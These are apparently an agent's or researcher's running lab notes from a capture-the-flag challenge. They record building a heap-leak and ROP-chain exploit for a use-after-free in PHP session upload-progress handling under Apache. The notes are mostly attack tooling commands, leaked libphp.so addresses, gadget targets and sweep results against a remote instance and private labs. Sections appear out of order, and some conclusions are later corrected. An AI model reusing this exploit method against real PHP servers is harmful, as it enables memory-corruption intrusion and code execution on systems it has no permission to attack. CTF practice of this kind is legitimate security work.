state is a reliable stage-1 generator, not a lucky one-shot. The consumer EOF rows are
the pair losing the worker between the two requests.

Upload size is not a lever either. At `-ulen 4096` the same shape leaks at
`-huge 32 64 128 192 256 384 512`, always `cookie=4096 mode=0x7f1677c00000 hits=98`,
with 0.3 s per row at 32 MiB against 0.7 s at 512 MiB. Cheap remote rows are therefore
possible: `-huge 32` costs about a tenth of the transfer.

Two config notes for the private lab. Each probe line in `htdocs/.htaccess` needs the
`php_value` prefix, and the base must be restored from `.htaccess.base` before
appending, otherwise a bare `session.use_strict_mode "0"` line gives
`Invalid command ... perhaps misspelled` in `cmplive-error.log` and every row comes
back `cookie=0` with EOF.

The instance serves the module the way `challenge.json` says: `GET /libphp.so` over
direct TLS returns 200 with 25712880 bytes, byte-identical to
`challenges/Den_gode_gamle_web_server/work/libphp.so`, so stage 2 can use the local
copy for gadget offsets without another fetch.

Remote rows go through either the shared bridge `127.0.0.1:8444` or a private one on
`8446`. While several sweeps run at once, rows intermittently fail at 0.2 to 0.8 s with
`perr=write tcp ...: broken pipe` for both requests while a plain `curl` GET on the same
bridge still answers 200 in 0.17 s. The failures are worker churn on the instance, not
the shape: `-keepalive false`, `-pairs 1`, `-plainprod` and `-ulen 1024` all fail and
recover the same way. The useful pattern is a retry loop that drops the broken-pipe
rows, in `tmp/remloop.tsv`.

## 146. Cheap positive control, gz sweep, and the size-class sweeps all flat

The private lab (port 8371, `.htaccess` = instance ini plus `session.use_strict_mode "0"`) is now a
cheap positive control: `-plain -huge 32 -n 841 -ulen 4096 -foff 0 -fsize <8..128>` leaks in 0.2-0.3 s
per row with `cookie=4096 decoded mode=0x7f1677c00000 hits=98 LEAK`. Leak width follows `-ulen`, and the
upload size is not a lever: 32 MiB works as well as 512 MiB. Some field sizes lose the consumer
(`cons=0 cerr=EOF`) instead of leaking: 16, 27, 32, 64, 88, 128 in that run.

The instance stays flat for everything tried in this stretch (`cookie=32 decoded=32 mode=0x0 hits=0`):

- `-ulen` x `-foff` grid at `-huge 32`: widths 1024..65536 x offsets 0/8/16.
- `-fsize` 8..79 at `-huge 512` (`-plain -ulen 4096 -foff 0`).
- `-forge-size` 8..48 dense, 8..23 with `-forge-off` 0x00/0x08, 16..56 paired with a 32-char session id,
  and `-fsize` 8..79 via the other harness.
- Producer field counts 501..8001 with the whole body gzipped and `Content-Encoding: gzip` (`-gz`).
- 32-character session ids (`-sid`/`-asid`) with matching forged blocks: three ids x three repeats.
- Churn and progress-pair shapes: `-churn 4/20/60`, `-pairs 2/3`, `-predup 2/6`.

The `Accept-Encoding` experiment is done: none 3713 B, `identity` 3431, `gzip` 1916,
`gzip;q=0.5,identity;q=0.9` 1916, `br` 3713 - the response size only changes the printed body, every row
still returns a 32-char cookie.

`-forge-size 27` produced one `cookie=2304 decoded=1973` row, but six repeats of that exact tuple all
returned `cookie=32`, so it is not reproducible and is treated as noise for now.

Harness note: `-forge-size` below about `forge-off + 8` makes the builder panic in `buildB`, and those
rows look like a hit to the sweep filter; use `-forge-off 0x00` or `0x08` when sweeping small headers.
Rows that finish in 0.2-1 s with `prod=0 cons=0 perr=EOF` or broken pipe are transport failures on the
TLS bridge, not rungs; real remote rows cost 8-101 s.

## 147. Strict mode decides the leak width, and the fill test says which block survives

Two lab points, both with `session.use_strict_mode` as the only difference:

- private lab 8371 (instance ini plus `php_value session.use_strict_mode "0"`):
  `-plain -huge 32 -n 841 -ulen 4096 -foff 0 -fsize <8..128>` leaks in 0.2-0.3 s per row,
  `cookie=4096 mode=0x7f1677c00000 hits=98 LEAK`. Failures at 16, 27, 32, 64, 88, 128 are the consumer
  dying (`cons=0 cerr=EOF`), not a different shape.
- mirror lab 8140 (instance ini, strict mode On): the same rows are all `cookie=32`, any field size.

That gives a clean reading of the instance: the printed cookie length is the forged `zend_string.len`
that validation accepted, and `session.sid_length` is 32, so under strict mode only a length of 32
survives `_php_session_id_valid()`. Confirmed on the instance: `-ulen 32` returns a 32-character cookie,
`-ulen 4096` also returns 32 characters, and `-ulen` 1024..65536 x `-foff` 0/8/16 are all flat.

Three further instance observations from this stretch:

- `-show` reports `pcname="" ccname="PHPSESSID"`, so the session is read from the `Cookie` header and the
  producer sends none, as expected.
- Submitting `-sid deadbeefcafebabedeadbeefcafebab0` returns a different 32-hex id, so the instance
  regenerates rather than echoing; the reclaimed block is therefore a freshly generated id, and the
  pointer bytes we want are only visible if the forged length outlives validation.
- `-fill` is a byte value, not a string (`-fill 81` for `Q`). With `-ulen 32` and a `Q` fill the cookie
  stays hex in the lab, so a short forged field does not simply echo our payload.

The upstream PoC's own stage 1 shape also misses on the current instance: two attempts, both
`[dbg] cookie len=32 modes=[]` and `HEAP_LEAK_FAILED`, with `zif=0x59d8e0 dtor=0x7b2dd0 htdata=0x690d8`.

Working set for remote work stays `-plain -huge 512 -n 841 -ulen 4096 -foff 0` with `-fsize` in the small
range; `-huge 32` rows broken-pipe over the TLS bridge while 512 MiB answers in 8-101 s.

## 128. The leak switch is presenting no Cookie id at all (2026-12-03 16:02)

Private lab `tmp/lab2` (port 8371, plain HTTP, TLS front `socat` on 8447), shape `-huge 64 -n 841 -ulen 4096`, `.htaccess` = base + `php_value session.use_strict_mode "0"`:

| shape | result |
| --- | --- |
| no `-sid`, no `-ck` | `cookie=4096 mode=0x7f1677c00000 hits=99 LEAK` at `t=0.3s` |
| `-sid deadbeefcafebabe0123456789abcdef -ck 32` | `cookie=32 mode=0x0 hits=0` at `t=0.3s` |
| `-plain` (with or without `-sid`/`-ck`) | `perr=write tcp ...: broken pipe t=0.2s` |

Two conclusions that correct section 127.

1. `-plain` is only a transport property. Through every `socat` front (8444 instance, 8446 instance, 8447 lab) and direct TLS to `...:1337` it costs the row with a broken pipe. It is not part of the leak recipe.
2. What puts the printed string in the freed block is *letting PHP invent the session id*. When we present our own id in the `Cookie`, that block stays alive and the server prints 32 characters.

Same shape under strict mode 1 prints `cookie=32` with an unrelated random hex id, so strict 0 plus a server-generated id is the working combination in the lab.

Driver gain: `-show` now also prints `pcname=` and `ccname=`, the cookie names the producer and consumer answered with. On the instance the producer never sets a cookie (`pcname=""`) and only the consumer's reply carries `PHPSESSID`, freshly random per row.

Remote rows with the same shape are flat: `-huge 512 -n 841 -ulen 4096` gives `prod=200 cons=200 cookie=32 mode=0x0 hits=0` at `t=5.6s` and `t=27.2s`. `PUT /.htaccess` now answers `403`, so the probe lines have to be written before whatever resets them.

## 129. `-ckdump` captures the whole leaked string, and it carries more than the base (2026-12-03 16:06)

`dgwsleak` gained `-ckdump <prefix>`: on every row whose cookie exceeds 32 bytes it writes the decoded
cookie to `<prefix>-<pair>-<len>.bin`. Built, mirrored (`MIRROR-OK`), and used in the private lab under
strict 0 with `-huge 64 -n 841 -ulen 4096`: one row at `t=0.3s` wrote `tmp/labck-0-4096.bin`, 4096 bytes.

The dump is not just the mode word. After 48 bytes of `L`/`A` filler it holds a run of 16-byte records,
each eight bytes of hash followed by an eight-byte pointer, separated by 16 bytes of `V`:

```
00000030: e1d6 8974 4093 e8d3 a070 ca77 167f 0000   -> 0x7f1677ca70a0
00000060: 0f9b 197e 2a5b f1ca c070 ca77 167f 0000   -> 0x7f1677ca70c0
00000090: e1d6 8974 4093 e823 f070 ca77 167f 0000   -> 0x7f1677ca70f2(?)
```

Every pointer is inside `libphp.so`, which is mapped at `0x7f1677c00000`, so the same 4096 bytes that
give the base also give `base+0xa70xx` style targets. That is the measured placement stage 2 has been
assuming from the ASLR-off lab: section 122 recorded the chain text at a fixed `0x7ffff7001718`, and
this dump is the address-randomised equivalent of the same block.

Open sweep, still running at the time of writing, all rows `prod=200 cons=200 cookie=32 mode=0x0 hits=0`:
`-ulen` 56, 64, 128, 256, 512, 1024, 2048, 8192, 16384 (`tmp/remul.tsv`), the untried knobs
`-chunk -predup -pgap -warmup -rotate -churn -foff -keepalive -delay -fill` (`tmp/remknobs.tsv`),
progress value lengths `-pvlen 32 128 512 2048` with `-foff 8 16` and `-fsize 4096` (`tmp/rempv.tsv`),
and `-ulen` 4096/8192 at `-n` 841/4096 (`tmp/remnp.tsv`).

## 130. Leak content is self-sufficient: base plus value chunks (2026-12-03, late)

New driver capability: `dgwsleak -ckdump <prefix>` writes the decoded `Set-Cookie` value to
`<prefix>-<pair>-<len>.bin` whenever the cookie exceeds 32 bytes, so a leak can be parsed offline.
First use captured the private-lab leak in 0.3 s: `tmp/labck-0-4096.bin`, 4096 bytes.

New analysis tool `bin/leakparse` (`tmp/leakparse/main.go`, mirrored to
`solver/leakparse/main.go`) walks a captured leak eight bytes at a time and reports every word that
looks like a user-space pointer, with its offset, its distance to the page-aligned base, and the
delta to the previous pointer. It also histograms the deltas.

Result for the private lab (`tmp/lab2`, `session.use_strict_mode 0`, shape `-huge 64 -n 841
-ulen 4096`): 99 pointer-shaped words starting at offset 0x38, all inside `libphp.so`
(base `0x7f1677c00000`, range `+0xa70a0` to `+0xa7fc0`), laid out as 16-byte hash-plus-pointer
records. Consecutive deltas are only 0x10, 0x20, 0x30, 0x40 and 0x50 (histogram
0x20 x24, 0x30 x24, 0x10 x12, 0x40 x12, 0x00 x12, 0x50 x12).

Consequence: one leak answers both unknowns. The mode word gives the `libphp.so` base, and the
pointer run gives the real value-chunk addresses, so `chainbuild -stage chain` can take
`-vals tmp/lab/vals-lab2.txt` instead of the modelled `-stride 0x68` layout. That build produced
`tmp/lab/spec-chain-lab2b.json` and `tmp/lab/ck-lab2b.hex` (624 bytes) whose value slots hold
live addresses: `value[20]` carries the flag path text, `value[4]` and `value[6]` carry
`0x7f1677d8b8f6`, and the buffer pointer is `0x7f1677ca7410`.

Stage two in the lab still prints the static page: `labfuzz -host 127.0.0.1:8447 -tls -mode mix
-cmode get -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckseq <chain hex> -ckurl -chunked`
returns `200 3431 865d9a2f3a09e5bd` for the producer and all three consumers, and a groom sweep
over `-ckgroom` 0, 8, 16, 20, 24, 26, 28, 30 keeps `Set-Cookie` at 32 hex characters with no
`NC3{` in any header or body. The chain therefore has not reached the value slot yet.

Remote instance state, fresh pod, about 700 rows: every row is `cookie=32 mode=0x0 hits=0` with
`ccname=PHPSESSID` and an empty producer cookie. Flat over `-ulen` 24 to 16384, `-huge` 8/64/512,
`-n` 841/2048/4096, `-foff` 0 to 128, `-cn` 8/24/64 with `-clen` 24/40, `-gn` 2 to 48 with
`-glen` 24 to 96, `-pvlen` 3 to 2048, and the `-pname` names `NC3PROGRESS`,
`PHP_SESSION_UPLOAD_PROGRESS`, `UPLOAD_PROGRESS`, `task`, `upload_progress`. Rows now cost 2 to
15 seconds, so a full axis is affordable.

The writable ini surface on this pod is fixed: `PUT /.htaccess` answers 403 on eight consecutive
tries, `PUT /.user.ini` and `PUT /probe.txt` answer 405, and `PUT /index.php` answers 200. The
remote therefore keeps `session.use_strict_mode 1`, which is the setting under which the lab also
prints `cookie=32`. The open question is whether a request-side allocation can push the generated
session-id string into the freed upload-progress bucket without an ini change.

## 148. `-fill` is a length, `-huge 32` is the cheap remote row, and the two containers disagree

Corrected knob reading. `-fill` is the **consumer filler field length in bytes** (default 48,
minimum 6), not a fill character (`challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go:567`). The leaked row printed with
`-fill 48` begins `cookie_prefix="LAAAAAAAA…\x15<4ul\xa0p\xcaw\x16\x7f\x00\x00"`, so our filler
run sits at the start of the printed string and the leftover heap with pointers follows it. This
matters because the filler length is what decides how many bytes of the reused slot stay ours and
how many are the neighbours we want to read.

Cheap remote shape. Over the TLS bridge, `-huge 32` **without** `-plain` gives `prod=200 cons=200`
rows in **1 to 3 seconds**. `-huge 512` rows cost 34 to 58 seconds, and `-plain` rows broken-pipe
at 0.3 to 0.6 seconds. Every remote axis should now be swept at `-huge 32 -ulen 4096`, which makes
a few hundred tuples affordable inside one lease. One exception: `-ulen 32` makes the producer
broken-pipe (`prod=0 perr=broken pipe`) while `-ulen 4096` is clean.

Remote grids, all `cookie=32 decoded=32 mode=0x0 hits=0` with a pure-hex cookie:

| sweep | file | rows |
| --- | --- | --- |
| `-fill` {48,24,96} x `-fsize` {8..128, 18 values} at `-huge 32 -ulen 4096 -foff 0` | `tmp/instgrid.tsv` | 54 |
| `-fsize` {8,12,24,28,36,40,48,56,72,79} at the exact lab tuple `-huge 32 -n 841 -ulen 4096 -foff 0` | `tmp/insth32.tsv` | 10 |
| `-fill` 8..256 at `-huge 512 -ulen 4096 -fsize 24` | `tmp/instfill2.tsv` | 16 |
| `-ulen` {64..16384} x `-fsize` {8,24,40,56,72,79} | `tmp/instulgrid.tsv` | 54 |

The printed 32 characters really are a session id and not a short leak: `-show` on a verified row
prints `cookie_prefix="2f370d379cce90061a5b8504a98c656d" ccname="PHPSESSID"`, i.e. lowercase hex.

Session-id knobs do not move the observable. `-sid` sets the id the producer posts (`main.go:595`),
and `-ck` presents an id in the `Cookie` header (`main.go:348` to `357`). Posting a 4096-character
id made of `chr(1)`, `chr(2)`, `chr(3)`, `chr(4)`, `chr(5)`, `chr(32)` or `chr(65)`, and the 36-char
string `0123456789abcdef0123456789abcdefcafe`, all return `cookie=32` hex. `-ck` with 4096 copies of
byte 0x01, 0x02 or 0x04 gives `prod=0 perr=connection reset by peer`, while byte 0x00 and `Z` return
`cookie=32`. So under strict mode the printed string is always the regenerated 32-character id,
whatever we submit.

New config evidence from the containers themselves, which beats the notes. `docker exec <c> php -i`
on the two containers we run:

| setting | `dgws8426` (challenge image, `htdocs/live.php` 3431 B) | `php2shell-8426` (upstream PoC lab) |
| --- | --- | --- |
| `session.use_strict_mode` | **Off** | **On** |
| `session.use_only_cookies` | **On** | **Off** |
| `session.save_path` | no value | `/tmp` |
| `session.sid_length` / `sid_bits_per_character` | 32 / 4 | 32 / 4 |
| `session.serialize_handler` | php | php |
| `session.upload_progress.enabled` / `.cleanup` | On / On | On / On |
| `memory_limit` | **128M** | **8M** |
| `post_max_size` / `upload_max_filesize` | **8M / 2M** | **64M / 64M** |
| `output_buffering`, `max_input_vars` | 0, 1000 | 0, 1000 |
| extra ini | only `docker-php-ext-{sodium,opcache}.ini` | `conf.d/zz-php2shell.ini` |

The upstream lab's `zz-php2shell.ini` is `display_errors Off`, `error_reporting E_ALL`,
`memory_limit 8M`, `post_max_size 64M`, `upload_max_filesize 64M`, `session.save_path "/tmp"`,
`session.use_strict_mode 1`, `session.use_cookies 1`, `session.upload_progress.enabled On`,
`.cleanup On`, `session.auto_start 0`, `output_buffering 0`, `max_input_vars 1000`,
`session.use_only_cookies 0`.

That means the two labs differ in four settings at once, so the earlier "strict mode is the switch"
conclusion (section 147) is only half controlled: it shows strict On versus Off changes the
observable, but it does not exclude `use_only_cookies`, `memory_limit` or `save_path` as the real
switch, because those also differ between the container that leaks and the container that does not.
The next lab experiment should therefore ablate one setting at a time against the container we
control (`php2shell-8426`, port 8089, bridged at 8443 and 8445) rather than adding more remote grids.

The page itself offers no second channel: `work/index.php` (3431 B) contains no `<?php`, no `echo`,
no `$_SESSION`, `$_GET` or `$_POST`, so the `Set-Cookie` header is the only observable.

## 131. Leak model refined; remote flatness continues (2026-12-03 16:18Z)

Model correction from the private lab (`tmp/lab2`, TLS front 8447). The string the
server puts in `Set-Cookie` is the id PHP generates for the request, not a buffer we
choose. Its reported length is read from the `zend_string` header of the chunk that
generation landed in, so the length is a probe of the allocator state:

| request shape | cookie length | meaning |
| --- | --- | --- |
| no `Cookie:` header, `-huge 64 -n 841 -ulen 4096` | 4096 | generation reused the freed `arData` chunk, so the reply prints its 4096 bytes |
| `-sid … -ck 32` | 32 | PHP copies our id, so we read our own 32 characters back |

`bin/leakparse` on the captured 4096-byte reply (`tmp/labck-0-4096.bin`, 99 pointer-shaped
words from offset 0x38) shows a 16-byte hash+pointer record layout inside `libphp.so` at
`base+0xa70a0` … `base+0xa7fc0`, i.e. the leak returns the serialized session hash itself.
Deltas between consecutive pointers repeat as 0x10/0x20/0x30/0x40/0x50, so one reply gives
both the `libphp.so` base and the addresses of the value chunks the chain must target.

Groom placement test: `-ckseq` of 40 `A` bytes with `-ckgroom` 0/4/8/12/16/20/24/26/28/32/40
returns a fresh 32-hex `PHPSESSID` every time, never our characters. So the groomed cookie
strings are not the chunk the printed id comes from; they only shift allocator state.

Remote (`…8c26bda6ba880cb3…:1337`, bridges 8444 and 8446). Added to the flat list in
section 130, all `cookie=32 mode=0x0 hits=0`:

- fresh worker pool after `instance 26 terminate && create` (lease now 17:16:24Z): the first
  five rows on the new pool, `-huge` 8/64/512 with `-ulen` 512/2048/4096/8192 and `-n` 841/2048/4096
- `-pairs` 8 and 24 (eight or 24 producer/consumer pairs on the same keepalive connection,
  so the freed chunk and the id allocation share a worker)
- `-cn` 8/16/24/96/192 with `-clen` 24/28/32/40 (many small cookie allocations to exhaust the
  small free lists before the id is generated), with and without `-gn`/`-glen` grooming
- `-ulen` across the bucket cliff: 296, 304, 312, 320, 336, 368, 400, 464, 528, 600
  (`session` chunk size classes change at 304 bytes)
- `-ppos` 0/2, `-fparts` 2/4, `-chunk` 4096/65536, `-fname data -fsize 4096`

Response bodies carry no pointers either: `bin/leakparse` on `tmp/rembody.pro` (3666 B) and
`tmp/rembody.con` (3730 B) reports no pointer-shaped words, so `Set-Cookie` is still the only
observable. Rows near 0.2-0.5 s with `prod=0 cons=0` and `perr=…broken pipe` or
`connection reset by peer` are transport failures through the socat bridge, not rungs.

## 132. Which knobs decide the leak, and the two stages in one picture

The leak switch is a single request property, confirmed by A/B on the private lab:

| request | result |
| --- | --- |
| no `Cookie:` header at all | `cookie=4096 mode=0x7f1677c00000 hits=99 LEAK` in 0.3 s |
| `-sid deadbeefcafebabe0123456789abcdef -ck 32` | `cookie=32 mode=0x0 hits=0` |
| `-plain` (chunked off) | `perr=…broken pipe` through every socat front and direct TLS |

So: let PHP invent the session id, and the id string is allocated into the chunk the
producer request freed, which is what makes the reply long. `-ulen` then picks that chunk
size, which is why `-ulen` moves the cookie length in the lab. `-plain` is only a transport
property of the driver (chunked versus one write); it changes which front the request
survives, not the leak.

Stage 2 with measured addresses, on the same lab: `bin/leakparse` wrote the 99 value
addresses to `tmp/lab/vals-lab2b.txt`, and

```
bin/chainbuild -stage chain -base 0x7f1677c00000 -heap 0x7f1677ca7000 -stride 0x20 -voff 0 \
  -vals tmp/lab/vals-lab2b.txt -flag-path /tmp/flag.txt \
  -out tmp/lab/spec-chain-lab2c.json -out-hex tmp/lab/ck-lab2c.hex
```

produced a 624-byte chain whose `value[20]` carries the `/tmp/flag.txt` text and whose
gadgets resolve into `libphp.so` (`0x7f1677d8b8f6`, buffer `0x7f1677ca7410`). Firing it with
`bin/labfuzz … -ckseq $(cat tmp/lab/ck-lab2c.hex) -ckgroom 26 -cklen 24 -ckurl -chunked`
returns the static-page digest `865d9a2f3a09e5bd` (3431 bytes) for producer and all three
consumers, with `Set-Cookie: PHPSESSID=<32 hex>; path=/` and no `NC3{` in header or body,
the same digest as the unmodified cookie runs. So the chain is well formed but is not yet
being executed: the value chunks the measured pointers name are not the chunks the cookie
text lands in. Next lever is `-ckhead`/`-cktail`/`-ckmid`/`-ckphase` placement against the
dumped headers, not more length grids.

Remote additions to the flat list, all `cookie=32 mode=0x0 hits=0`: `-ulen` 296, 304, 312,
320, 336, 368, 400, 464, 528, 600. The remote ini surface is unchanged this lease:
`PUT /.htaccess` answers 403, `PUT /probe.txt` and `/.user.ini` answer 405, so the per-dir
ini set stays fixed while the lease runs.

## 133 - stage 2 parses cleanly once each php_value starts with a non-NUL byte

The 500/571 rows were an Apache argument-count problem, not the ROP: a 24-byte value
whose first byte is 0x00 (`php_value session.referer_check "^@..."`) is stored as the empty
string, and `php_value takes two arguments, PHP Value Modifier` aborts the request. Values
with NULs only *after* byte 0 parse fine, so the rule is one non-zero leading byte per
chain value, and the two zero high bytes of each canonical pointer are free.

`tmp/lab/spec-chain-fix.json` sets byte 0 of values 0..3 (they are the unused mode words at
entry+0x00 and +0x18) to 1 and pads bytes 16..23 with `A`. Firing through the private lab:

```
rep=0 size=1048576 prod 200 3431 865d9a2f3a09e5bd | c0 ERR unexpected EOF
```

The producer answers the static 3431-byte page and the consumer's worker dies mid-response,
which is the UAF plus corrupted-`zend_ini_entry` restore firing on the measured layout. The
body is still the static page, so `php_printf` has not been reached yet: the callback is
reading the entry, but the format string / value pair at entry+0x08 and +0x10 is not the
`php_printf` + format-string combination the model assumes.

`chainbuild` gained `-ptrbytes`-style 6-byte pointer writes (`putAbs` honours `ptrBytes`) for
layouts where the two zero high bytes cost too much of the 24-byte value.

## 149. PUT is not a solve path, the container labs are PHP 8.4.26, and `-rand` search mode (2026-12-03 16:23Z)

Three facts that were assumed and are now measured.

**PUT only rewrites `index.php` and does not change what is served.** With the TLS bridge
on 8444: `PUT /p<ts>.php` with a `<?php … ?>` body returns `404`, and `PUT /index.php`
returns `200` while the following `GET /index.php` still serves the same 3431-byte 1998
page (verified by `wc -c`). So the writable-looking `PUT` is not a shortcut around the
heap chain; the leak is still the only route to code execution.

**Both container labs run PHP 8.4.26, the instance reports PHP/8.5.11.**

```
docker exec php2shell-8426 php -v   → PHP 8.4.26 (cli) (built: Oct 21 2026) (NTS)
docker exec dgws8426       php -v   → PHP 8.4.26 (cli) (built: Oct 21 2026) (NTS)
instance X-Powered-By               → PHP/8.5.11
```

That gap matters for every layout conclusion: `zend_mm` block sizes and the allocation
order inside `php_session_track_init()` are versioned code, so a free-list position found
in a 8.4.26 container does not have to be the same slot on 8.5.11.

**The ini comparison of §148 had the labels the wrong way round.** Re-read from the
running containers (`docker exec <c> php -i`, 16:21Z):

| setting | `dgws8426` (challenge image) | `php2shell-8426` (upstream PoC lab) |
|---|---|---|
| `session.use_strict_mode` | **Off** | **On** |
| `session.use_only_cookies` | On | Off |
| `session.save_path` | no value | `/tmp` |
| `memory_limit` | 128M | 8M |
| `post_max_size` / `upload_max_filesize` | 8M / 2M | 64M / 64M |
| `session.sid_length` / `sid_bits_per_character` | 32 / 4 | 32 / 4 |

Under strict mode the accepted id is exactly `sid_length` bytes with every byte `& ~0x7F`
below `sid_bits_per_character`, i.e. bytes 0-4 or 128-132. Probing the instance with a
32-byte Cookie id of each class (`-ck` with 32 copies of byte 0,1,2,3,4,5,128,131,132,90)
gives `cookie=32` for all ten rows, so the id content is not the lever either.

**The private lab is ini-groomed, which is the likeliest reason it leaks and the instance
does not.** `tmp/lab2/htdocs/.htaccess` sets about 26 `php_value` strings of 24 or 32
characters each (`session.name`, `session.save_path`, `session.serialize_handler`,
`session.referer_check`, `session.cookie_path`, `include_path`, `default_charset`,
`session.upload_progress.prefix/name`, `session.sid_length`, `gc_*`, …), several of them
holding bytes copied out of a previously leaked cookie, plus `memory_limit 4096M`,
`post_max_size 3G`, `upload_max_filesize 3G` and
`session.serialize_handler php_serialize`. Every one of those strings is allocated in the
request arena at module-init time, so the lab enters `session_start()` with a free list
the instance never has. That is a plausible single explanation for the lab-only 4096-byte
print, and it is not reachable through the request.

**Harness: `dgwsleak` gained a randomised layout search.** `-rand N -seed S` draws a fresh
combination per row over `huge` (8-512 MB), `ulen` (0x18-0x4000, 26 values), `n`, `fill`,
`fsize`, `foff`, `pvlen`, `fparts`, `cn`/`clen`, `gn`/`glen` and the Cookie-id length
(0, 24, 32, 40, 64, 128, 256, 1024, 4096 of `Z`, `A`, 0x00, 0x04, 0x80, 0x84), and posts a
fresh 32-hex id each row so the serialized-session chunk is not pinned to one size. Two
robustness fixes came out of the first run: the keep-alive connection is re-dialled after
any broken row (before that, one reset made every later row report `connection reset by
peer`), and `-show` now prints the cookie only on rows that are not plain 32-char hex, so
the log stays readable. A row is tagged `near` when the cookie is longer than 32 **or**
contains a byte outside `[0-9a-f]`.

Runs: `tmp/instrand.tsv` (400 rows, seed 1, before the re-dial fix), `tmp/instrand2.tsv`
(250 rows, seed 7, with re-dial and the Cookie-id axis).

## 150. Instance knob grid is flat at 32; the lab switch is the serialize handler

Renewed the lease twice during this stretch; the final `create` gave
`expires_at 2026-12-03T17:37:41Z` with the same hostname, so the two TLS bridges
(`127.0.0.1:8444` mine, `127.0.0.1:8446` the sibling's) stayed valid across the resets.

### Instance rows: every knob tuple printed 32

| sweep | file | shape | result |
|---|---|---|---|
| producer duplication | `tmp/remdup.tsv` | `-predup` {1,2,3,5} x `-huge` {8,32,64}, 12 rows | all `cookie=32` |
| small-class drain | `tmp/remdrain.tsv` | `-ulen` {24,32,40} x `-n` {4096,8192,16384,32768}, 12 rows | all `cookie=32` |
| cold worker | `tmp/remcold.tsv` | pod reset per row, `-ulen` {31,32,33,34,36,40} x `-n` {2048,8192}, 12 rows | all `cookie=32`, `prod=200 cons=200` |
| body size / memory | `tmp/remmem.tsv` | `-ulen` {4096,8192} x `-n` {4096..32768} = 16 MiB to 256 MiB body, 10 rows | all `cookie=32` |
| lab recipe verbatim | inline | `-huge 64 -ulen 4096 -n 1489 -fsize 64 -foff 0 -rotate 0 -warmup 4 -pairs 4` | `prod=200 cons=200 cookie=32` |
| cold 4k class | `tmp/remcold4k.tsv` | pod reset per row, `-ulen 4096` x `-huge` {16,64,128} x `-n` {841,1489} | in flight, first rows `cookie=32` |
| randomised layout | `tmp/instrand2.tsv` | `-rand 250 -seed 7`, 191 rows logged | 118 x `cookie=32`, 73 x `cookie=0`, nothing else |

That is more than 75 distinct knob tuples against the live instance, and the only
printed lengths are 32 and 0 (0 meaning the row died before a response). Draining the
id field's size class, extra producer passes, body size up to 256 MiB and a cold worker
all leave the printed length at 32.

### Local: the switch is an ini value, and `session.serialize_handler` decides serving

Built `tmp/lab3/` as an independent copy of the leaking lab: `php.ini`, `htdocs/index.php`
and `htdocs/.htaccess` copied from `tmp/lab2/`, and `httpd.conf` = `cmplive2.conf` with
`tmp/lab2` replaced by `tmp/lab3` and `Listen 8373`. `tmp/lab/php.ini` and
`tmp/lab2/php.ini` are byte-identical (`display_errors On`, `error_reporting E_ALL`,
`memory_limit 8M`, `post_max_size 64M`, `upload_max_filesize 64M`, `session.save_path
/tmp`, `session.use_strict_mode 1`, `session.upload_progress.enabled 1`, `.cleanup 1`,
`.min_freq 1000000`), `htdocs/index.php` is identical in both (3431 bytes), and all three
labs load the same module: `Apache/2.4.66 (Unix) PHP/8.5.11` from
`work/libphp.so`. So the labs differ only in `.htaccess` and the listening port.

Single-variable ini tests on 8140 (`-huge 64 -n 841 -ulen 4096`):

| `.htaccess` | GET | row |
|---|---|---|
| `php_value memory_limit "4096M"` | 200 | `cookie=32` |
| `php_value session.serialize_handler "php_serialize"` | 200 | `cookie=32` |
| `php_value memory_limit "512M"` | 200 | `cookie=32` |

Neither value alone moves the printed length. What the serialize handler does decide is
whether a row is served at all: with an unknown handler every row ends
`perr=EOF`/broken pipe, because PHP fatals at request shutdown with
`Fatal error: PHP Request Shutdown: Serialization handler "CACACACACACACACACACACACA"
cannot be found`. The same log also warns about `session.referer_check` (deprecated),
`default_charset`/`mbstring.internal_encoding` (unknown encoding), `session.sid_length`
(must be 22-256), `session.sid_bits_per_character` (4-6) and "no valid leading digits" for
`gc_maxlifetime`, `cookie_lifetime`, `gc_divisor` and `gc_probability`, which confirms the
`php_value` strings are parsed per request.

Variant rows on my own lab3, same shape `-huge 64 -ulen 4096 -n 841 -fsize 64 -foff 0
-pairs 2 -warmup 4`:

| `.htaccess` variant | GET | row |
|---|---|---|
| `tmp/pn/htaccess.txt` (1804 B, 34 lines, `serialize_handler "CACA..."`) | 000 | `cookie=0` |
| `tmp/lab2/htdocs/.htaccess.base` (399 B) | 200 | `cookie=32` |
| `tmp/lab2/htdocs/.htaccess.chain.keep` (1818 B) | 500 | `cookie=0` |
| lab2's current file (md5 `10ac5f2e...`, `serialize_handler "php_serialize"`) | 200 | `cookie=0` on both 8371 and 8373 |
| single line `session.serialize_handler "CACA..."` | 500 | `cookie=0` |

The 500 comes from Apache, not PHP: `[core:alert] ... .htaccess: php_value takes two
arguments, PHP Value Modifier`, i.e. one line's value is split into more than two
arguments, and the request kills its worker.

Two conclusions. First, the 4096-byte capture at 17:06 (`tmp/labck-0-4096.bin`) came from
a `.htaccess` variant that no longer exists on disk, so the leaking ini set has to be
re-derived by bisecting the 34 lines on lab3 rather than trusting the current file.
Second, an invalid serialize handler is a *serving* switch, not the leak switch: it costs
a worker restart per row and still prints 32.

### Still open

Which allocation, present in the leaking lab and absent on the instance, takes the chunk
the id lands in. Request-side knobs tried so far: `ulen`, `n`, `fill`, `foff`, `fsize`,
`fname`, `fparts`, `pvlen`, `pname`, `sname`, `gn/glen`, `cn/clen`, `ck`, `sid`, `ppos`,
`churn`, `predup`, `huge`, `pairs`, `warmup`, `rotate`, `keepalive`, `delay`, `chunk`,
`expect`.

## 134 zend_alloc layout, stride 0x38, and the -vlen axis

`tmp/lab2/htdocs/heap.php` (copy of the lab copy, served on 8371) reads the live prefork worker over HTTP, so layout is measured, not modelled.

- Worker maps this boot: `libphp.so` text base `0x7f1947e00000` (`r--p` at file offset 0, `r-xp` at `+0x178000`), `[heap]` = brk heap `55f3c6154000`-`55f3c646c000` (3.2 MB), `[anon:zend_alloc]` = `7f194b600000`-`7f194b800000`. The `.htaccess` `php_value` strings live in `zend_alloc`, not in `[heap]`, which is why the old needle search over `[heap]` returned nothing.
- Needle sweep `?arange=7f194b600000:200000:40000&alen=40000&n=<26 ruler strings>&pre=32&post=48` found 17 of the 26 values (the missing 9 are the five explicit hex values of the chain spec plus four that fell back to the default ruler). They sit at stride `0x38` (56): first hits `idx4 = 0x7f194b603050`, `idx5 = 0x7f194b603088`, `idx6 = 0x7f194b6030c0`, every delta `0x38`. Table saved as `tmp/lab/vals-zend.txt` (one hex address per line, in value order).
